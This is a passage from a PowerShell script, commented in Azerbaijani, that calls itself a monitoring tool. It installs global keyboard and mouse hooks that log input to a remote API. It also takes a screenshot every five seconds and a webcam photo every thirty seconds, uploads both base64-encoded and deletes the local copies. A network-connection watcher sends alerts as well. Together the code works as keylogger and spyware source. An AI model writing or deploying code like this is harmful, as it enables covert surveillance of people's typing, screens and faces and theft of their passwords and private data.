                    Invoke-WebRequest -Uri $global:apiLogEndpoint -Method POST -Body $data -ContentType "application/json" -TimeoutSec 5 -ErrorAction SilentlyContinue -UseBasicParsing | Out-Null
                }
                catch {
                    Add-Content -Path $global:logFile -Value "$timestamp`t[API-FAILED-MOUSE] $logEntry"
                }
            } else {
                Add-Content -Path $global:logFile -Value "$timestamp`t$logEntry"
            }
        }
        return [UserActivityHook]::CallNextHookEx($global:mouseHook, $nCode, $wParam, $lParam)
    }

    $modHandle = [UserActivityHook]::GetModuleHandle($null)
    $global:keyboardHook = [UserActivityHook]::SetWindowsHookEx([UserActivityHook]::WH_KEYBOARD_LL, $keyboardProc, $modHandle, 0)
    $global:mouseHook = [UserActivityHook]::SetWindowsHookEx([UserActivityHook]::WH_MOUSE_LL, $mouseProc, $modHandle, 0)

    # Arxa planda Screenshot Job
    $sJob = Start-Job -ScriptBlock {
        param($apiScreenshotEndpoint, $useAPI, $computerName, $screenshotFolder, $logFile)
        
        Add-Type -AssemblyName System.Windows.Forms, System.Drawing
        
        function Send-ScreenshotFile {
            param($filePath, $apiEndpoint, $hostName)
            
            try {
                if (-not (Test-Path $filePath)) { return $false }
                
                # Read and encode image as base64
                $imageBytes = [System.IO.File]::ReadAllBytes($filePath)
                $base64String = [System.Convert]::ToBase64String($imageBytes)
                
                # Create JSON payload
                $payload = @{
                    hostname = $hostName
                    timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                    filename = Split-Path $filePath -Leaf
                    data = $base64String
                } | ConvertTo-Json -Depth 10
                
                # Send request
                $response = Invoke-WebRequest -Uri $apiEndpoint -Method POST -Body $payload -ContentType "application/json" -TimeoutSec 10 -UseBasicParsing -ErrorAction Stop
                return $response.StatusCode -eq 200
            }
            catch {
                return $false
            }
        }
        
        while($true) {
            try {
                $bounds = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
                $bmp = New-Object System.Drawing.Bitmap $bounds.Width, $bounds.Height
                $g = [System.Drawing.Graphics]::FromImage($bmp)
                $g.CopyFromScreen($bounds.Location, [System.Drawing.Point]::Empty, $bounds.Size)
                
                $timestamp = Get-Date -Format 'yyyyMMdd_HHmmss_ffff'
                $screenshotFile = Join-Path $screenshotFolder "S_$timestamp.png"
                
                $bmp.Save($screenshotFile, [System.Drawing.Imaging.ImageFormat]::Png)
                $g.Dispose()
                $bmp.Dispose()
                
                # Send to API
                if ($useAPI -and (Test-Path $screenshotFile)) {
                    if (Send-ScreenshotFile -filePath $screenshotFile -apiEndpoint $apiScreenshotEndpoint -hostName $computerName) {
                        # Delete after successful upload
                        Remove-Item -Path $screenshotFile -Force -ErrorAction SilentlyContinue
                        Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[SCREENSHOT UPLOADED] $((Split-Path $screenshotFile -Leaf))"
                    } else {
                        # Keep local copy if upload fails
                        Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[SCREENSHOT UPLOAD FAILED] $screenshotFile"
                    }
                } else {
                    # Local save mode
                    if (Test-Path $screenshotFile) {
                        Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[SCREENSHOT SAVED] $screenshotFile"
                    }
                }
            }
            catch {
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[SCREENSHOT ERROR] $_"
            }
            
            Start-Sleep -Seconds 5
        }
    } -ArgumentList @($apiScreenshotEndpoint, $useAPI, $computerName, $screenshotFolder, $logFile)

    # Camera Screenshot Job (captures camera every 30 seconds)
    $cameraJob = Start-Job -ScriptBlock {
        param($apiCameraScreenshotEndpoint, $useAPI, $computerName, $screenshotFolder, $logFile)
        
        Add-Type -AssemblyName System.Drawing
        
        # Check for camera once at start
        $camerasFound = $false
        try {
            $query = "Select * from Win32_PnPDevice where name LIKE '%camera%' OR name LIKE '%webcam%' OR name LIKE '%Integrated Camera%'"
            $cameras = Get-WmiObject -Query $query -ErrorAction SilentlyContinue
            if ($cameras) {
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-DETECTED] $($cameras.Name)"
                $camerasFound = $true
            } else {
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-NOT-DETECTED] No physical camera hardware. Will still attempt FFmpeg capture (e.g., virtual camera)"
                $camerasFound = $true  # Allow capture attempts even without detected hardware
            }
        } catch {
            Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-CHECK-ERROR] $_"
            $camerasFound = $true  # Continue anyway
        }
        
        if (-not $camerasFound) {
            # This condition will rarely happen now
            while ($true) { Start-Sleep -Seconds 60 }
        }
        
        $cameraCounter = 0
        $lastCaptureTime = Get-Date
        
        while($true) {
            try {
                # Attempt camera capture every 30 seconds
                if ((Get-Date) -ge $lastCaptureTime.AddSeconds(30)) {
                    $camerafolder = Join-Path $screenshotFolder "camera"
                    if (-not (Test-Path $camerafolder)) { 
                        New-Item -ItemType Directory -Path $camerafolder -ErrorAction SilentlyContinue | Out-Null 
                    }
                    
                    $timestamp = Get-Date -Format 'yyyyMMdd_HHmmss_ffff'
                    $outputFile = Join-Path $camerafolder "CAMERA_$timestamp.jpg"
                    
                    # Try FFmpeg first
                    try {
                        $ffmpegPath = Get-Command ffmpeg -ErrorAction SilentlyContinue
                        if (-not $ffmpegPath) {
                            $ffmpegPath = "C:\ProgramData\chocolatey\bin\ffmpeg.exe"  # Fallback path
                        }
                        
                        if ($ffmpegPath -or (Test-Path "C:\ProgramData\chocolatey\bin\ffmpeg.exe")) {
                            Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-CAPTURE] Using ffmpeg to capture from Integrated Camera"
                            
                            # Try to capture from "Integrated Camera" or fallback to "camera"
                            $output = & "C:\ProgramData\chocolatey\bin\ffmpeg.exe" -f dshow -i video="Integrated Camera" -vframes 1 -q:v 2 "$outputFile" -loglevel error 2>&1
                            
                            if (-not (Test-Path $outputFile)) {
                                # Fallback: try generic "camera" device name
                                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-FALLBACK] Trying generic camera device name"
                                $output = & "C:\ProgramData\chocolatey\bin\ffmpeg.exe" -f dshow -i video="camera" -vframes 1 -q:v 2 "$outputFile" -loglevel error 2>&1
                            }
                            
                            if (Test-Path $outputFile) {
                                $fileSize = (Get-Item $outputFile).Length
                                if ($fileSize -gt 0) {
                                    Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-SAVED] $outputFile ($fileSize bytes)"
                                    
                                    # Try to send to API
                                    if ($useAPI) {
                                        try {
                                            $imageBytes = [System.IO.File]::ReadAllBytes($outputFile)
                                            $base64String = [System.Convert]::ToBase64String($imageBytes)
                                            
                                            $payload = @{
                                                hostname = $computerName
                                                timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                                                filename = Split-Path $outputFile -Leaf
                                                data = $base64String
                                            } | ConvertTo-Json -Depth 10
                                            
                                            $response = Invoke-WebRequest -Uri $apiCameraScreenshotEndpoint -Method POST -Body $payload -ContentType "application/json" -TimeoutSec 15 -UseBasicParsing -ErrorAction SilentlyContinue
                                            if ($response.StatusCode -eq 200) {
                                                Remove-Item -Path $outputFile -Force -ErrorAction SilentlyContinue
                                                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-UPLOADED] Success"
                                            } else {
                                                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-UPLOAD-FAILED] HTTP $($response.StatusCode)"
                                            }
                                        } catch {
                                            Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-API-ERROR] $_"
                                        }
                                    }
                                } else {
                                    Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-CAPTURE-FAILED] File created but empty (0 bytes)"
                                    Remove-Item -Path $outputFile -Force -ErrorAction SilentlyContinue
                                }
                            } else {
                                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-CAPTURE-FAILED] Could not capture from camera"
                            }
                        } else {
                            Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-FFMPEG-NOT-FOUND] ffmpeg command not available"
                        }
                    } catch {
                        Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-FFMPEG-ERROR] $_"
                    }
                    
                    $lastCaptureTime = Get-Date
                }
            }
            catch {
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[CAMERA-LOOP-ERROR] $_"
            }
            
            Start-Sleep -Seconds 5
        }
    } -ArgumentList @($apiCameraScreenshotEndpoint, $useAPI, $computerName, $screenshotFolder, $logFile)

    # Network Connection Monitoring Job
    Write-Host "Starting network connection monitor..." -ForegroundColor Cyan
    $networkJob = Start-Job -ScriptBlock {
        param($networkDatabasePath, $apiNetworkAlertEndpoint, $useAPI, $computerName, $logFile)
        
        # Define functions inside the job scope
        function Get-ActiveNetworkConnections {
            try {
                $connections = @()
                
                # Get established connections using netstat
                $netstat = netstat -ano | Where-Object { $_ -match "ESTABLISHED" } | ForEach-Object {
                    $parts = $_ -split '\s+' | Where-Object { $_ }
                    if ($parts.Count -ge 5) {
                        [PSCustomObject]@{
                            Protocol = $parts[0]
                            LocalAddress = $parts[1]
                            RemoteAddress = $parts[2]
                            State = $parts[3]
                            PID = $parts[4]
                        }
                    }
                }
                
                # Enrich with process information
                $netstat | ForEach-Object {
                    try {
                        $process = Get-Process -Id $_.PID -ErrorAction SilentlyContinue
                        $connections += [PSCustomObject]@{
                            Protocol = $_.Protocol
                            LocalAddress = $_.LocalAddress
                            RemoteAddress = $_.RemoteAddress
                            State = $_.State
                            PID = $_.PID
                            ProcessName = if ($process) { $process.Name } else { "Unknown" }
                            Timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                        }
                    }
                    catch {
                        $connections += [PSCustomObject]@{
                            Protocol = $_.Protocol
                            LocalAddress = $_.LocalAddress
                            RemoteAddress = $_.RemoteAddress
                            State = $_.State
                            PID = $_.PID
                            ProcessName = "Unknown"
                            Timestamp = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                        }
                    }
                }
                
                return $connections
            }
            catch {
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[Network Monitor] Error getting connections: $_"
                return @()
            }
        }
        
        function Get-ConnectionHash {
            param([PSCustomObject]$Connection)
            
            # Include remote port for better uniqueness
            $remoteHost = $Connection.RemoteAddress -split ':' | Select-Object -First 1
            $remotePort = $Connection.RemoteAddress -split ':' | Select-Object -Last 1
            $connectionString = "$($Connection.Protocol):$($remoteHost):$($remotePort):$($Connection.ProcessName)"
            $hashBytes = [System.Security.Cryptography.SHA256]::Create().ComputeHash([System.Text.Encoding]::UTF8.GetBytes($connectionString))
            return -join ($hashBytes | ForEach-Object { $_.ToString('x2') })
        }
        
        function Initialize-ConnectionDatabase {
            param([string]$DatabasePath)
            
            $dbDirectory = Split-Path -Parent $DatabasePath
            if (-not (Test-Path $dbDirectory)) {
                New-Item -ItemType Directory -Path $dbDirectory | Out-Null
            }
            
            if (-not (Test-Path $DatabasePath)) {
                # NEW DATABASE - Capture current connections as baseline
                $currentConnections = Get-ActiveNetworkConnections
                $baselineConnections = @()
                
                foreach ($conn in $currentConnections) {
                    $connHash = Get-ConnectionHash -Connection $conn
                    $baselineConnections += [PSCustomObject]@{
                        hash = $connHash
                        protocol = $conn.Protocol
                        remoteAddress = $conn.RemoteAddress
                        processName = $conn.ProcessName
                        localAddress = $conn.LocalAddress
                        firstSeen = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                        isBaseline = $true
                    }
                }
                
                $initialDb = @{
                    collectorStartedAt = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                    firstNewConnectionDetected = $false
                    baselineConnections = $baselineConnections
                    seenConnections = $baselineConnections
                }
                $initialDb | ConvertTo-Json -Depth 10 | Set-Content -Path $DatabasePath
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[NETWORK-MONITOR] Initialized database with $($baselineConnections.Count) baseline connection(s)"
                return $initialDb
            }
            
            try {
                $content = Get-Content -Path $DatabasePath -Raw
                return $content | ConvertFrom-Json
            }
            catch {
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[Network Monitor] Error reading database, reinitializing: $_"
                
                # Capture current connections as baseline
                $currentConnections = Get-ActiveNetworkConnections
                $baselineConnections = @()
                
                foreach ($conn in $currentConnections) {
                    $connHash = Get-ConnectionHash -Connection $conn
                    $baselineConnections += [PSCustomObject]@{
                        hash = $connHash
                        protocol = $conn.Protocol
                        remoteAddress = $conn.RemoteAddress
                        processName = $conn.ProcessName
                        localAddress = $conn.LocalAddress
                        firstSeen = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                        isBaseline = $true
                    }
                }
                
                $initialDb = @{
                    collectorStartedAt = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                    firstNewConnectionDetected = $false
                    baselineConnections = $baselineConnections
                    seenConnections = $baselineConnections
                }
                $initialDb | ConvertTo-Json -Depth 10 | Set-Content -Path $DatabasePath
                return $initialDb
            }
        }
        
        function Update-ConnectionDatabase {
            param(
                [string]$DatabasePath,
                [PSCustomObject]$Database,
                [array]$CurrentConnections,
                [string]$Hostname
            )
            
            $newConnections = @()
            
            # Ensure seenConnections array exists (for backward compatibility)
            if (-not $Database.seenConnections) {
                $Database.seenConnections = @()
            }
            
            # Rebuild seenConnections with updated lastSeen values
            $updatedSeenConnections = @()
            
            foreach ($conn in $CurrentConnections) {
                $connHash = Get-ConnectionHash -Connection $conn
                $knownConn = $Database.seenConnections | Where-Object { $_.hash -eq $connHash }
                
                if (-not $knownConn) {
                    # This is a NEW connection (not in baseline or previous)
                    
                    # Determine if this is the first new connection after baseline
                    $isFirstNewConnection = -not $Database.firstNewConnectionDetected
                    
                    $newConnEntry = [PSCustomObject]@{
                        hash = $connHash
                        protocol = $conn.Protocol
                        remoteAddress = $conn.RemoteAddress
                        processName = $conn.ProcessName
                        localAddress = $conn.LocalAddress
                        firstSeen = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                        lastSeen = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                        isBaseline = $false
                        isFirstNewAfterBaseline = $isFirstNewConnection
                    }
                    
                    $newConnections += $newConnEntry
                    $updatedSeenConnections += $newConnEntry
                    
                    # Mark that we've detected the first new connection
                    if ($isFirstNewConnection) {
                        $Database.firstNewConnectionDetected = $true
                    }
                }
                else {
                    # Connection already seen, update last seen by creating new object
                    $updatedConn = [PSCustomObject]@{
                        hash = $knownConn.hash
                        protocol = $knownConn.protocol
                        remoteAddress = $knownConn.remoteAddress
                        processName = $knownConn.processName
                        localAddress = $knownConn.localAddress
                        firstSeen = $knownConn.firstSeen
                        lastSeen = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
                        isBaseline = $knownConn.isBaseline
                        isFirstNewAfterBaseline = if ($knownConn.isFirstNewAfterBaseline) { $true } else { $false }
                    }
                    $updatedSeenConnections += $updatedConn
                }
            }
            
            # Update database with new seen connections
            $Database.seenConnections = $updatedSeenConnections
            
            # Save database
            try {
                $Database | ConvertTo-Json -Depth 10 | Set-Content -Path $DatabasePath
            }
            catch {
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[NETWORK-MONITOR] Error saving database: $_"
            }
            
            return $newConnections
        }
        
        function Send-FirstTimeConnectionAlert {
            param(
                [string]$ApiEndpoint,
                [PSCustomObject]$Alert,
                [string]$Hostname
            )
            
            try {
                # Determine alert type based on whether this is first connection after baseline
                $alertType = if ($Alert.isFirstNewAfterBaseline) {
                    "INITIAL_SETUP_CONNECTION"
                } else {
                    "FIRST_TIME_CONNECTION"
                }
                
                $payload = @{
                    hostname = $Hostname
                    alertType = $alertType
                    severity = "INFO"
                    protocol = $Alert.protocol
                    remoteAddress = $Alert.remoteAddress
                    processName = $Alert.processName
                    detectedAt = $Alert.firstSeen
                    firstSeen = $Alert.firstSeen
                    message = if ($alertType -eq "INITIAL_SETUP_CONNECTION") {
                        "Initial setup connection (after baseline): $($Alert.processName) connecting to $($Alert.remoteAddress) via $($Alert.protocol)"
                    } else {
                        "New network connection detected: $($Alert.processName) connecting to $($Alert.remoteAddress) via $($Alert.protocol)"
                    }
                } | ConvertTo-Json
                
                $response = Invoke-WebRequest -Uri $ApiEndpoint -Method POST -Body $payload -ContentType "application/json" -TimeoutSec 5 -UseBasicParsing -ErrorAction Stop
                
                if ($response.StatusCode -eq 200) {
                    Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[NETWORK-ALERT-SENT] [$alertType] $($Alert.processName) -> $($Alert.remoteAddress)"
                    return $true
                }
            }
            catch {
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[NETWORK-ALERT-FAILED] $_"
            }
            
            return $false
        }
        
        # Initialize network database
        $database = Initialize-ConnectionDatabase -DatabasePath $networkDatabasePath
        Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[NETWORK-MONITOR] Database initialized at: $networkDatabasePath"
        
        $checkInterval = 30  # Check every 30 seconds
        $lastCheck = Get-Date
        
        while ($true) {
            try {
                if ((Get-Date) -ge $lastCheck.AddSeconds($checkInterval)) {
                    # Get current connections
                    $currentConnections = Get-ActiveNetworkConnections
                    
                    if ($currentConnections.Count -gt 0) {
                        # Update database and get new connections
                        $newConnections = Update-ConnectionDatabase -DatabasePath $networkDatabasePath -Database $database -CurrentConnections $currentConnections -Hostname $computerName
                        
                        # Send alerts for new connections
                        if ($newConnections.Count -gt 0) {
                            Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[NETWORK-MONITOR] Found $($newConnections.Count) new connection(s)"
                            
                            foreach ($newConn in $newConnections) {
                                # Only send alert if not already sent
                                if (-not $newConn.alertSent) {
                                    if ($useAPI) {
                                        if (Send-FirstTimeConnectionAlert -ApiEndpoint $apiNetworkAlertEndpoint -Alert $newConn -Hostname $computerName) {
                                            # Mark as sent in database
                                            $dbRecord = $database.connections | Where-Object { $_.hash -eq $newConn.hash }
                                            if ($dbRecord) {
                                                $dbRecord.alertSent = $true
                                            }
                                        }
                                    }
                                    
                                    Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[NEW-CONNECTION] $($newConn.processName) -> $($newConn.remoteAddress) ($($newConn.protocol))"
                                }
                            }
                        }
                    }
                    
                    $lastCheck = Get-Date
                }
            }
            catch {
                Add-Content -Path $logFile -Value "$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff')`t[NETWORK-MONITOR-ERROR] $_"
            }
            
            Start-Sleep -Seconds 5
        }
    } -ArgumentList @($networkDatabasePath, $apiNetworkAlertEndpoint, $useAPI, $computerName, $logFile)

    # Aktiv Monitorinq Loop (Ping kəsilənə qədər)
    $msg = New-Object MsgLoop+MSG
    $lastCheck = Get-Date

    try {
        while ($true) {
            # Check if stop was requested (Ctrl+C or script termination)
            if ($global:stopRequested) {
                Write-Host "Stop requested, breaking monitoring loop..." -ForegroundColor Yellow
                break
            }
            
            # 15 saniyədən bir interneti yoxla
            if ((Get-Date) -gt $lastCheck.AddSeconds(15)) {
                if (-not (Test-InternetConnection)) { 
                    Write-Warning "İnternet kəsildi! Gözləmə rejiminə keçilir..."
                    break 
                }
                $lastCheck = Get-Date
            }

            # Windows mesajlarını emal et (Hook-lar üçün şərtdir)
            while ([MsgLoop]::PeekMessage([ref]$msg, [IntPtr]::Zero, 0, 0, 1)) {
                [MsgLoop]::TranslateMessage([ref]$msg) | Out-Null
                [MsgLoop]::DispatchMessage([ref]$msg) | Out-Null
            }
            Start-Sleep -Milliseconds 10
        }
    }
    finally {
        # Cleanup on exit (when internet is lost or script is stopped)
        Write-Host "Stopping monitoring services..." -ForegroundColor Yellow
        [UserActivityHook]::UnhookWindowsHookEx($global:keyboardHook) | Out-Null
        [UserActivityHook]::UnhookWindowsHookEx($global:mouseHook) | Out-Null
        
        # Stop screenshot job
        if ($sJob) {
            Stop-Job $sJob -ErrorAction SilentlyContinue
            Remove-Job $sJob -ErrorAction SilentlyContinue
        }
        
        # Stop camera job
        if ($cameraJob) {
            Stop-Job $cameraJob -ErrorAction SilentlyContinue
            Remove-Job $cameraJob -ErrorAction SilentlyContinue
        }
        
        # Stop network monitoring job
        if ($networkJob) {
            Stop-Job $networkJob -ErrorAction SilentlyContinue
            Remove-Job $networkJob -ErrorAction SilentlyContinue
        }
        
        Write-Host "Monitoring services stopped." -ForegroundColor Green
    }
}